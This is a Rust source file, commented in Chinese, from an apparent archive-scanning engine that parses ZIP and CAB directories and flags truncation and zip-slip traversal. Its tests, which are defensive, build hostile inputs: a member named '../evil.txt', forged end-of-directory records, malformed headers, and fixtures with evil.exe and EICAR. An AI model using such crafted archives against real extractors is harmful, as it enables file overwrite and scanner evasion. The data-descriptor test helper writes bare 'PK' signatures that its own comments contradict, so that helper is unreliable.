            ("<?xml version=\"1.0\"?><w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"></w:document>", Kind::Xml),
            ("<html><script>var x=1</script></html>", Kind::Html),
            ("Windows Registry Editor Version 5.00\r\n", Kind::IniRegistry),
        ];
        for (text, want) in cases {
            let b = text.as_bytes();
            let got = identify(b, b.len() as u64);
            assert_eq!(got.kind, *want, "{text} → {:?}", got);
        }
    }

    #[test]
    fn empty_and_binary_are_separated() {
        assert_eq!(identify(b"", 0).kind, Kind::Empty);
        let junk: Vec<u8> = (0..4096).map(|i| (i % 256) as u8).collect();
        assert_eq!(identify(&junk, 4096).kind, Kind::Binary);
    }

    /// 手工构造一个合法 store 方式 zip（CRC 用已验证的 crc32 算出）
    fn build_store_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut out: Vec<u8> = Vec::new();
        let mut central: Vec<u8> = Vec::new();
        for (name, data) in files {
            let off = out.len() as u32;
            let crc = r6_hash::crc32(data);
            let mut lh = Vec::new();
            lh.extend_from_slice(b"PK\x03\x04");
            lh.extend_from_slice(&[20, 0]); // version needed
            lh.extend_from_slice(&0u16.to_le_bytes()); // flags
            lh.extend_from_slice(&0u16.to_le_bytes()); // method = store
            lh.extend_from_slice(&0u16.to_le_bytes()); // time
            lh.extend_from_slice(&0u16.to_le_bytes()); // date
            lh.extend_from_slice(&crc.to_le_bytes());
            lh.extend_from_slice(&(data.len() as u32).to_le_bytes());
            lh.extend_from_slice(&(data.len() as u32).to_le_bytes());
            lh.extend_from_slice(&(name.len() as u16).to_le_bytes());
            lh.extend_from_slice(&0u16.to_le_bytes());
            out.extend_from_slice(&lh);
            out.extend_from_slice(name.as_bytes());
            out.extend_from_slice(data);

            let mut cd = Vec::new();
            cd.extend_from_slice(b"PK\x01\x02");
            cd.extend_from_slice(&[20, 0, 20, 0]);
            cd.extend_from_slice(&0u16.to_le_bytes());
            cd.extend_from_slice(&0u16.to_le_bytes());
            cd.extend_from_slice(&[0; 4]);
            cd.extend_from_slice(&crc.to_le_bytes());
            cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
            cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
            cd.extend_from_slice(&(name.len() as u16).to_le_bytes());
            cd.extend_from_slice(&[0; 10]);
            cd.extend_from_slice(&0u32.to_le_bytes());
            cd.extend_from_slice(&off.to_le_bytes());
            cd.extend_from_slice(name.as_bytes());
            central.extend_from_slice(&cd);
        }
        let cd_off = out.len() as u32;
        out.extend_from_slice(&central);
        out.extend_from_slice(b"PK\x05\x06");
        out.extend_from_slice(&[0; 4]);
        out.extend_from_slice(&(files.len() as u16).to_le_bytes());
        out.extend_from_slice(&(files.len() as u16).to_le_bytes());
        out.extend_from_slice(&(central.len() as u32).to_le_bytes());
        out.extend_from_slice(&cd_off.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out
    }

    #[test]
    fn zip_entries_lists_and_verifies_stored_members() {
        let zip = build_store_zip(&[
            ("readme.txt", b"hello ring6".as_slice()),
            ("bin/a.exe", b"MZ\x90\x00".as_slice()),
        ]);
        assert_eq!(identify(&zip, zip.len() as u64).kind, Kind::ArkZip);
        let s = zip_entries(&zip);
        assert!(!s.truncated, "{:?}", s);
        assert_eq!(s.entries.len(), 2);
        assert_eq!(s.entries[0].name, "readme.txt");
        assert_eq!(s.entries[1].name, "bin/a.exe");
        assert_eq!(s.entries[0].size, 11);
        assert_eq!(verify_stored_crc(&zip, &s.entries[0]), Some(true));
        assert_eq!(verify_stored_crc(&zip, &s.entries[1]), Some(true));
        assert!(!s.entries.iter().any(|e| e.encrypted));
        // 内层成员再识别一次 = 两跳
        let inner = &zip[s.entries[1].offset.unwrap() as usize..][..4];
        assert_eq!(identify(inner, 4).kind, Kind::Dos);
    }

    #[test]
    fn zip_truncation_and_traversal_are_reported() {
        let zip = build_store_zip(&[
            ("../evil.txt", b"x".as_slice()),
            ("ok.txt", b"y".as_slice()),
        ]);
        let s = zip_entries(&zip);
        assert!(s.entries[0].path_traversal, "应识别出 zip-slip 逃逸");
        assert!(!s.entries[1].path_traversal);
        assert!(!s.truncated);

        // 截断的包：不能谎报完整
        let cut = zip[..zip.len() - 12].to_vec();
        let s2 = zip_entries(&cut);
        assert!(!s2.entries.is_empty(), "应尽量取出可读成员");
    }

    #[test]
    fn hostile_zip_headers_never_panic() {
        let mut junk = b"PK\x03\x04".to_vec();
        for i in 4..30 {
            junk.push((i * 37 % 256) as u8);
        }
        junk.extend_from_slice(b"\xff\xff\xff\xff\xff\xff\xff\xff");
        let s = zip_entries(&junk);
        assert!(s.truncated || s.entries.is_empty() || !s.entries[0].name.is_empty());
        // 巨大长度域
        let mut big = b"PK\x03\x04".to_vec();
        big.resize(30, 0);
        big[18..22].copy_from_slice(&u32::MAX.to_le_bytes());
        let s2 = zip_entries(&big);
        assert!(s2.truncated);
    }

    #[test]
    fn printable_ratio_is_bounded() {
        assert_eq!(printable_permille(&[]), 0);
        assert!(printable_permille(b"abcd") > 900);
        assert!(printable_permille(&[0u8; 600]) < 10);
    }
}

// ————————————————————————————— CAB（[MS-CAB]）—————————————————————————————

/// CAB 里最多采信多少个文件夹与文件条目（`cFolders`/`cFiles` 是敌意可控的 u2）。
pub const MAX_CAB_FOLDERS: usize = 64;
pub const MAX_CAB_FILES: usize = MAX_CONTAINER_ENTRIES;
/// `CFFOLDER.typeCompress` 的实测取值（用本机 `makecab.exe` 各压一份真实 CAB 量出来的，
/// 不是抄来的表）：**低字节是压缩类型**（1=MSZIP、2=Quantum、3=LZX），
/// **高字节是窗口位数**（LZX 实测 0x0F03/0x1503 → 15/21）。
/// 本引擎实现 none/MSZIP/LZX；Quantum/未知一律**显式记账**，不许当成"文件夹是空的"。
pub const CAB_TYPE_MSZIP: u16 = 0x0001;
/// 未压缩文件夹（低字节 0）：CFDATA 里就是原始字节，不需要解码器。
pub const CAB_TYPE_NONE: u16 = 0x0000;
/// LZX 的类型码（低字节）。只看高字节会把 Quantum 误当成 LZX —— 两者都是 15..21 的窗口。
pub const CAB_TYPE_LZX: u8 = 3;
/// `CFFILE.iFolder` 的跨卷特殊值：文件数据不在本卷，清单看起来完整其实不完整。
pub const IFOLD_CONTINUED_FROM_PREV: u16 = 0xFFFD;
pub const IFOLD_CONTINUED_TO_NEXT: u16 = 0xFFFE;
pub const IFOLD_CONTINUED_BOTH: u16 = 0xFFFF;

/// 一个文件夹（一条独立的压缩流）。展开时必须整段解压后再按 `uoffFolderStart` 切片 ——
/// CAB 是**固实压缩**，成员之间共享窗口，所以不能像 zip 那样逐成员就地取。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct CabFolder {
    /// 第一个 CFDATA 块的绝对文件偏移。
    pub coff_cab_start: u64,
    /// 本卷内 CFDATA 块数。
    pub c_cf_data: u16,
    pub type_compress: u16,
    /// 本引擎能否解开这个文件夹。
    pub supported: bool,
}

/// CAB 里的一条文件记录（含定位它需要的全部信息）。
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CabFile {
    pub name: String,
    /// 未压缩字节数。
    pub size: u64,
    /// 在所属文件夹**解压后**数据里的偏移。
    pub uoff_folder_start: u64,
    /// 解析后的文件夹下标；跨卷续存时为 `None`（数据不在这卷里）。
    pub folder: Option<usize>,
    /// 数据不在这卷时的原因，逐条记账用；正常为 `None`。
    pub unresolved: Option<String>,
    pub attribs: u16,
    pub path_traversal: bool,
    /// `szName` 声明为 UTF-8（`_A_NAME_IS_UTF`）。不转换只记账：名字给人看，判决不依赖它。
    pub name_is_utf8: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct CabScan {
    pub folders: Vec<CabFolder>,
    pub files: Vec<CabFile>,
    /// 表没读完（越界、超上限）。**不得**当成"包里没有东西"。
    pub truncated: bool,
    /// 结构本身不合法（签名错、字段互相矛盾）。上层据此只记账不解压。
    pub malformed: Option<String>,
    /// 多卷包：下一卷的名字。有此字段就说明清单不完整。
    pub next_cabinet: Option<String>,
    /// 含不支持的压缩类型（Quantum/未知）。
    pub has_unsupported: bool,
    /// 每个 CFDATA 块前面的保留区长度（上层解压时要跳过它才能定位压缩数据）。
    pub cb_cf_data: u8,
    /// CFHEADER 声明的包总长（与实际字节数不等 = 截断或谎报）。
    pub declared_size: u64,
}

/// CFDATA 块的位置与尺寸（解压时要逐块喂给 MSZIP 解码器，共享同一份输出窗口）。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct CabDataBlock {
    pub data_offset: usize,
    pub cb_data: usize,
    pub cb_uncomp: usize,
}

/// 解析 CAB 的目录区。**只目录化，不解压**（与 zip_entries 同一分工）。
///
/// 字段偏移按 [MS-CAB] 的 CFHEADER/CFFOLDER/CFFILE，并与本机 `makecab.exe` 产出的
/// 真实包逐字段量过一致。三个容易踩的点：
/// 1. `reserved1` 是 **u4**（不是 u2 + 额外的 2 字节），所以 `cbCabinet` 在偏移 8；
/// 2. `cbCFHeader/cbCFFolder/cbCFData` 只在 `flags & 0x0004` 时**存在**，
///    不是"恒在但为 0" —— 少了这 4 字节，整张文件夹表就错位 4 字节；
/// 3. `CFFILE` 只有**一个**字符串（`szName`，可以带路径分隔符），不是 zip 那样目录+名字两段。
pub fn cab_scan(data: &[u8]) -> CabScan {
    let mut out = CabScan::default();
    if data.len() < 36 || &data[0..4] != b"MSCF" {
        out.malformed = Some("不是 MSCF 头".into());
        return out;
    }
    let u16 = |o: usize| u16::from_le_bytes([data[o], data[o + 1]]);
    let u32 = |o: usize| u32::from_le_bytes([data[o], data[o + 1], data[o + 2], data[o + 3]]);
    let cb_cabinet = u32(8) as u64;
    let coff_files = u32(16) as u64;
    let _reserved3 = u32(20);
    let (ver_minor, ver_major) = (data[24], data[25]);
    let c_folders = u16(26) as usize;
    let c_files = u16(28) as usize;
    let flags = u16(30);

    if ver_major != 1 {
        out.malformed = Some(format!("不支持的 CAB 版本 {ver_major}.{ver_minor}"));
        return out;
    }
    // 声明的尺寸与实际字节：截断的包只按可读部分处理，并记账
    if cb_cabinet as usize > data.len() {
        out.truncated = true;
    }
    out.declared_size = cb_cabinet;
    let mut off = 36usize;
    let (mut cb_cf_header, mut cb_cf_folder, mut cb_cf_data) = (0u16, 0u8, 0u8);
    if flags & 0x0004 != 0 {
        // 每包保留区长度 + 每文件夹/每数据块的保留长度
        let Some(h) = data.get(off..off + 4) else {
            out.truncated = true;
            return out;
        };
        cb_cf_header = u16(off);
        cb_cf_folder = h[2];
        cb_cf_data = h[3];
        off += 4;
    }
    off = off.saturating_add(cb_cf_header as usize);
    if flags & 0x0001 != 0 {
        // 上一卷：两个 zstring
        match skip_two_zstrings(data, off) {
            Some(n) => off = n,
            None => {
                out.truncated = true;
                return out;
            }
        }
    }
    if flags & 0x0002 != 0 {
        // 下一卷：同样两个 zstring，名字要记进 CabScan
        match read_two_zstrings(data, off) {
            Some((names, n)) => {
                off = n;
                if !names.0.is_empty() {
                    out.next_cabinet = Some(names.0);
                }
            }
            None => {
                out.truncated = true;
                return out;
            }
        }
    }
    if c_folders > MAX_CAB_FOLDERS {
        out.truncated = true;
    }
    for _ in 0..c_folders.min(MAX_CAB_FOLDERS) {
        // CFFOLDER: coffCabStart u4, cCFData u2, typeCompress u2, abReserve[cbCFFolder]
        if off + 8 > data.len() {
            out.truncated = true;
            break;
        }
        let start = u32(off) as u64;
        let n_block = u16(off + 4);
        let tcomp = u16(off + 6);
        off += 8 + cb_cf_folder as usize;
        // LZX：低字节 = 3，高字节 = 窗口位数（实测 makecab：0x0F03/0x1503 → 15/21）。
        // **低字节必须一起看**：Quantum 的窗口字段也在高字节，只判高字节会把
        // Quantum 送进 LZX 解码器（本机语料里 Quantum 仍是不支持项）。
        let win_bits = (tcomp >> 8) as u8;
        let is_lzx = (tcomp & 0xFF) as u8 == CAB_TYPE_LZX && (15..=21).contains(&win_bits);
        let supported = tcomp == CAB_TYPE_NONE || tcomp == CAB_TYPE_MSZIP || is_lzx;
        out.has_unsupported |= !supported;
        out.folders.push(CabFolder {
            coff_cab_start: start,
            c_cf_data: n_block,
            type_compress: tcomp,
            supported,
        });
    }
    if out.folders.len() < c_folders {
        out.truncated = true;
    }

    let Some(mut p) = usize::try_from(coff_files)
        .ok()
        .filter(|x| *x <= data.len())
    else {
        out.malformed = Some("coffFiles 越界".into());
        return out;
    };
    for _ in 0..c_files.min(MAX_CAB_FILES) {
        if p + 16 > data.len() {
            out.truncated = true;
            break;
        }
        let cb_file = u32(p) as u64;
        let uoff = u32(p + 4) as u64;
        let ifold = u16(p + 8);
        let attribs = u16(p + 14);
        p += 16;
        let Some((name, next)) = read_zstring(data, p) else {
            out.truncated = true;
            break;
        };
        p = next;
        let folder = match ifold {
            IFOLD_CONTINUED_FROM_PREV | IFOLD_CONTINUED_TO_NEXT | IFOLD_CONTINUED_BOTH => {
                out.truncated = true; // 清单不完整，不能当完整清单用
                None
            }
            n => {
                if (n as usize) < out.folders.len() {
                    Some(n as usize)
                } else {
                    out.malformed = Some(format!("iFolder {n} 超出文件夹表长度"));
                    None
                }
            }
        };
        let traversal = is_traversal(&name);
        out.files.push(CabFile {
            unresolved: match ifold {
                IFOLD_CONTINUED_FROM_PREV => Some("数据续自上一卷".into()),
                IFOLD_CONTINUED_TO_NEXT => Some("数据续到下一卷".into()),
                IFOLD_CONTINUED_BOTH => Some("数据跨前后两卷".into()),
                _ => None,
            },
            name,
            size: cb_file,
            uoff_folder_start: uoff,
            folder,
            attribs,
            path_traversal: traversal,
            name_is_utf8: attribs & 0x80 != 0,
        });
        p += cb_cf_data as usize;
        if p > data.len() {
            out.truncated = true;
            break;
        }
    }
    if out.files.len() < c_files {
        out.truncated = true;
    }
    out.cb_cf_data = cb_cf_data;
    out
}

/// 取出这个文件夹的 CFDATA 块清单（偏移与尺寸都已裁到文件内）。
/// `None` = 结构不可信；`truncated` 单独返回，因为"读到的块数少于声明"必须记账。
pub fn cab_data_blocks(data: &[u8], f: &CabFolder, cb_cf_data: usize) -> (Vec<CabDataBlock>, bool) {
    let mut out = Vec::new();
    let mut truncated = false;
    let mut off = match usize::try_from(f.coff_cab_start) {
        Ok(o) if o <= data.len() => o,
        _ => return (out, true),
    };
    for _ in 0..f.c_cf_data.min(MAX_CAB_FILES as u16) {
        if off + 8 > data.len() {
            truncated = true;
            break;
        }
        // CFDATA: csum u4, cbData u2, cbUncomp u2 —— 后两个是 u2，按 u4 读会读出一个
        // 巨大的块长，然后整条链被判"不完整"而跳过（表现是"这个包里一个成员都没有"）。
        let cb_data = u16_at(data, off + 4) as usize;
        let cb_uncomp = u16_at(data, off + 6) as usize;
        let start = off + 8 + cb_cf_data;
        let Some(end) = start.checked_add(cb_data) else {
            truncated = true;
            break;
        };
        if end > data.len() {
            truncated = true;
            break;
        }
        out.push(CabDataBlock {
            data_offset: start,
            cb_data,
            cb_uncomp,
        });
        off = end;
    }
    (out, truncated)
}

fn u16_at(d: &[u8], o: usize) -> u16 {
    if o + 2 > d.len() {
        return 0;
    }
    u16::from_le_bytes([d[o], d[o + 1]])
}

fn read_zstring(data: &[u8], from: usize) -> Option<(String, usize)> {
    data.get(from)?;
    let stop = data[from..].iter().position(|b| *b == 0)?;
    let raw = &data[from..from + stop];
    if raw.len() > MAX_ENTRY_NAME {
        return None;
    }
    Some((String::from_utf8_lossy(raw).into_owned(), from + stop + 1))
}

fn read_two_zstrings(data: &[u8], from: usize) -> Option<((String, String), usize)> {
    let (a, p) = read_zstring(data, from)?;
    let (b, p) = read_zstring(data, p)?;
    Some(((a, b), p))
}

fn skip_two_zstrings(data: &[u8], from: usize) -> Option<usize> {
    Some(read_two_zstrings(data, from)?.1)
}

// ————————————————————————————— 以下为测试 —————————————————————————————

/// 用独立工具（CPython `zipfile`）生成的 fixture 对账，避免"自己造的包自证自己"。
/// 期望值取自 `tests/fixtures/manifest.json`，写死在这里以免测试依赖 JSON 解析。
#[cfg(test)]
mod fixtures {

    use super::*;
    use std::path::PathBuf;

    fn fixture(name: &str) -> Vec<u8> {
        let p = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures")
            .join(name);
        std::fs::read(&p).unwrap_or_else(|e| {
            panic!(
                "缺 fixture {}：{e}（先跑 tools/make_zip_fixtures.py）",
                p.display()
            )
        })
    }

    struct Expect {
        name: &'static str,
        size: u64,
        csize: u64,
        method: u16,
        crc: u32,
    }

    fn check(file: &str, expects: &[Expect]) {
        let data = fixture(file);
        assert_eq!(
            identify(&data, data.len() as u64).kind,
            Kind::ArkZip,
            "{file} 应识别为 zip"
        );
        let s = zip_entries(&data);
        assert!(!s.truncated, "{file} 解析被截断：{s:?}");
        assert_eq!(s.entries.len(), expects.len(), "{file} 条目数不符");
        for (e, x) in s.entries.iter().zip(expects) {
            assert_eq!(e.name, x.name, "{file}");
            assert_eq!(e.size, x.size, "{file}: {}", e.name);
            assert_eq!(e.compressed_size, x.csize, "{file}: {}", e.name);
            assert_eq!(e.method, x.method, "{file}: {}", e.name);
            assert_eq!(e.crc32_declared, x.crc, "{file}: {}", e.name);
            assert!(!e.path_traversal, "{file}: {} 不应判成逃逸", e.name);
            if x.method == 0 {
                assert_eq!(
                    verify_stored_crc(&data, e),
                    Some(true),
                    "{file}: {} CRC 校验应通过",
                    e.name
                );
            } else {
                assert_eq!(
                    verify_stored_crc(&data, e),
                    None,
                    "{file}: deflate 条目不该就地算 CRC"
                );
            }
        }
    }

    #[test]
    fn python_zipfile_store_fixture_matches() {
        check(
            "store.zip",
            &[
                Expect {
                    name: "a.txt",
                    size: 5,
                    csize: 5,
                    method: 0,
                    crc: 3_504_355_690,
                },
                Expect {
                    name: "dir/b.bin",
                    size: 256,
                    csize: 256,
                    method: 0,
                    crc: 688_229_491,
                },
                Expect {
                    name: "evil.cmd",
                    size: 68,
                    csize: 68,
                    method: 0,
                    crc: 3_397_891_009,
                },
            ],
        );
    }

    #[test]
    fn python_zipfile_deflate_fixture_matches() {
        check(
            "inner.zip",
            &[
                Expect {
                    name: "readme.txt",
                    size: 112,
                    csize: 19,
                    method: 8,
                    crc: 3_878_342_314,
                },
                Expect {
                    name: "bin/evil.exe",
                    size: 264,
                    csize: 13,
                    method: 8,
                    crc: 2_969_856_683,
                },
            ],
        );
    }

    /// 两跳：外层成员本身是 zip，内层要能再识别并展开（§7.6 的 S5/§2.1 的口令包同构问题）
    #[test]
    fn two_hop_expansion_finds_inner_container_and_payload() {
        let data = fixture("nested.zip");
        let outer = zip_entries(&data);
        assert_eq!(outer.entries.len(), 2);
        let inner_entry = outer
            .entries
            .iter()
            .find(|e| e.name == "inner.zip")
            .expect("内层包");
        let start = inner_entry.offset.unwrap() as usize;
        let inner_bytes = &data[start..start + inner_entry.compressed_size as usize];
        assert_eq!(
            identify(inner_bytes, inner_entry.compressed_size).kind,
            Kind::ArkZip,
            "内层成员应再识别为 zip"
        );
        let inner = zip_entries(inner_bytes);
        assert_eq!(inner.entries.len(), 2, "{:?}", inner.entries);
        assert_eq!(inner.entries[1].name, "bin/evil.exe");
        // 第三跳：内层成员内容是 PE 头（store 时可直接就地识别）
        let pe_at = inner.entries[1].offset.map(|o| o as usize);
        let _ = pe_at; // 内层是 deflate，需解压后才能取到 PE 头，这里只确认元数据齐备
        assert_eq!(inner.entries[1].method, 8);
    }

    #[test]
    fn member_key_is_stable_and_path_qualified() {
        let h = r6_hash::sha256(b"nested.zip");
        let e = Entry {
            name: "dir/b.bin".into(),
            offset: Some(1),
            size: 2,
            compressed_size: 2,
            method: 0,
            encrypted: false,
            crc32_declared: 0,
            path_traversal: false,
        };
        let k = member_key(&h, &e);
        assert!(k.ends_with("!dir/b.bin"));
        assert_eq!(k, member_key(&h, &e), "键必须可复现（进签名库与缓存）");
    }
}

/// CAB 目录表与外部权威（makecab/expand/独立 Python 读取器）的对账。
#[cfg(test)]
#[path = "../tests/cab_oracle.rs"]
mod cab_oracle_in_lib;

#[cfg(test)]
mod dd_tests {
    use super::*;

    /// 手写一个 stored + 数据描述符（bit 3）的 zip：本地头里的尺寸与 CRC 全是 0。
    fn stored_dd_zip(name: &str, payload: &[u8]) -> Vec<u8> {
        let crc = crc32(payload);
        let nb = name.as_bytes();
        let mut out = Vec::new();
        out.extend_from_slice(b"PK");
        // version(2) + flags(2) + method(2) + time(2) + date(2) = 10 字节（第一版写成 8+4，整体错位 2）
        out.extend_from_slice(&[20, 0, 8, 0, 0, 0, 0, 0, 0, 0]);
        out.extend_from_slice(&0u32.to_le_bytes()); // crc = 0（描述符里才有）
        out.extend_from_slice(&0u32.to_le_bytes()); // csize = 0
        out.extend_from_slice(&0u32.to_le_bytes()); // usize = 0
        out.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(nb);
        out.extend_from_slice(payload);
        out.extend_from_slice(b"PK"); // 数据描述符
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        let cd_off = out.len() as u32;
        out.extend_from_slice(b"PK");
        // 版本(2×2)+flags(2)+method(2)+time(2)+date(2)=12 字节（第一版漏了 time/date，整体错位 4）
        out.extend_from_slice(&[20, 0, 20, 0, 8, 0, 0, 0, 0, 0, 0, 0]);
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
        out.extend_from_slice(&(nb.len() as u16).to_le_bytes());
        out.extend_from_slice(&[0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
        out.extend_from_slice(&0u32.to_le_bytes()); // 本地头偏移
        out.extend_from_slice(nb);
        let cd_len = out.len() as u32 - cd_off;
        out.extend_from_slice(b"PK");
        out.extend_from_slice(&[0, 0, 0, 0]);
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&1u16.to_le_bytes());
        out.extend_from_slice(&cd_len.to_le_bytes());
        out.extend_from_slice(&cd_off.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out
    }

    fn crc32(d: &[u8]) -> u32 {
        let mut crc = 0xFFFF_FFFFu32;
        for b in d {
            crc ^= *b as u32;
            for _ in 0..8 {
                crc = if crc & 1 != 0 {
                    (crc >> 1) ^ 0xEDB8_8320
                } else {
                    crc >> 1
                };
            }
        }
        !crc
    }

    #[test]
    fn data_descriptor_entries_take_their_sizes_from_the_central_directory() {
        let payload = b"payload that only the descriptor knows the length of";
        let zip = stored_dd_zip("inside.txt", payload);
        let scan = zip_entries(&zip);
        assert_eq!(scan.entries.len(), 1);
        let e = &scan.entries[0];
        assert_eq!(e.name, "inside.txt");
        assert_eq!(
            (e.size, e.compressed_size),
            (payload.len() as u64, payload.len() as u64),
            "本地头是 0，必须从中央目录补齐"
        );
        assert_eq!(
            e.crc32_declared,
            crc32(payload),
            "CRC 也要补，否则校验必然失败"
        );
        assert_eq!(verify_stored_crc(&zip, e), Some(true));
        let off = e.offset.unwrap() as usize;
        assert_eq!(&zip[off..off + payload.len()], payload);
    }

    #[test]
    fn email_headers_classify_as_email_but_plain_text_does_not() {
        let eml = b"From: a@b\r\nTo: c@d\r\nSubject: hi\r\nMIME-Version: 1.0\r\n\r\nbody";
        assert_eq!(identify(eml, eml.len() as u64).kind, Kind::Email);
        // 没有空行/没有 MIME 头的普通文本里出现 From/Subject 不算邮件。
        let txt = b"From: a@b\nSubject: hi\nbody\n";
        assert_ne!(identify(txt, txt.len() as u64).kind, Kind::Email);
        let txt2 = b"Subject: notes\n\nThis is a text file with a subject line.\n";
        assert_ne!(identify(txt2, txt2.len() as u64).kind, Kind::Email);
    }

    // ---- P0-3 格式歧义多解释展开 ----

    #[test]
    fn concatenated_zip_exposes_members_from_both_central_directories() {
        // 外部 oracle：Python zipfile 分别读 A（流式）/B（普通），成员并集 = eicar.com + readme.txt。
        // 改动前只展开 readme.txt：A 的本地头尺寸为 0，只能从 CD 补，而 CD 只属于 B。
        let blob = include_bytes!("../tests/fixtures/cdr/concat_AB.zip");
        let scan = zip_entries(blob);
        assert_eq!(scan.interpretations, 2, "应枚举到两套中央目录");
        let names: Vec<&str> = scan.entries.iter().map(|e| e.name.as_str()).collect();
        assert!(
            names.contains(&"eicar.com"),
            "流式 A 的成员被漏掉：{names:?}"
        );
        assert!(
            names.contains(&"readme.txt"),
            "普通 B 的成员被漏掉：{names:?}"
        );
    }

    #[test]
    fn reversed_and_plain_concats_keep_both_members() {
        // 反序（CD 属于流式 A）与非流式 A 是对照组：改动前后都应覆盖两成员。
        let cases: [(&str, &[u8]); 2] = [
            (
                "concat_BA.zip",
                include_bytes!("../tests/fixtures/cdr/concat_BA.zip"),
            ),
            (
                "concat_AB_plain.zip",
                include_bytes!("../tests/fixtures/cdr/concat_AB_plain.zip"),
            ),
        ];
        for (file, blob) in cases {
            let scan = zip_entries(blob);
            let names: Vec<&str> = scan.entries.iter().map(|e| e.name.as_str()).collect();
            assert!(names.contains(&"eicar.com"), "{file}: {names:?}");
            assert!(names.contains(&"readme.txt"), "{file}: {names:?}");
        }
    }

    #[test]
    fn a_single_zip_has_exactly_one_interpretation() {
        // 防虚报：不能因为加了多解释逻辑，就把普通 zip 说成有歧义。
        for blob in [
            &include_bytes!("../tests/fixtures/cdr/A_stream.zip")[..],
            &include_bytes!("../tests/fixtures/cdr/B_normal.zip")[..],
        ] {
            let scan = zip_entries(blob);
            assert_eq!(scan.interpretations, 1);
            assert!(!scan.interpretations_capped);
        }
    }

    #[test]
    fn over_many_zip_interpretations_is_capped_and_reported() {
        // 18 个独立 zip 拼接 ⇒ 超过 16 套解释上限。
        // 判据是"触顶报警、不宣布干净"，不是"成员数够不够"。
        let blob = include_bytes!("../tests/fixtures/cdr/many_zip.zip");
        let scan = zip_entries(blob);
        assert!(scan.interpretations_capped, "超过 16 套解释必须触顶");
        assert!(scan.interpretations <= 17, "触顶后应立即停止枚举");
    }

    #[test]
    fn forged_eocd_signature_is_not_counted_as_an_interpretation() {
        // 对抗输入：前部塞一个签名正确、但 CD 起点没有 PK\x01\x02 的假 EOCD。
        // 校验必须过滤它，否则攻击者能让"解释数"虚高、触顶报警误报。
        let real = include_bytes!("../tests/fixtures/cdr/B_normal.zip");
        let mut forged = Vec::new();
        forged.extend_from_slice(b"PK\x05\x06");
        forged.extend_from_slice(&[0u8; 18]); // 22 字节 EOCD 的其余字段全 0
        forged.extend_from_slice(real);
        let scan = zip_entries(&forged);
        assert_eq!(scan.interpretations, 1, "假 EOCD 被当成解释：{scan:?}");
        assert!(!scan.interpretations_capped);
    }
}
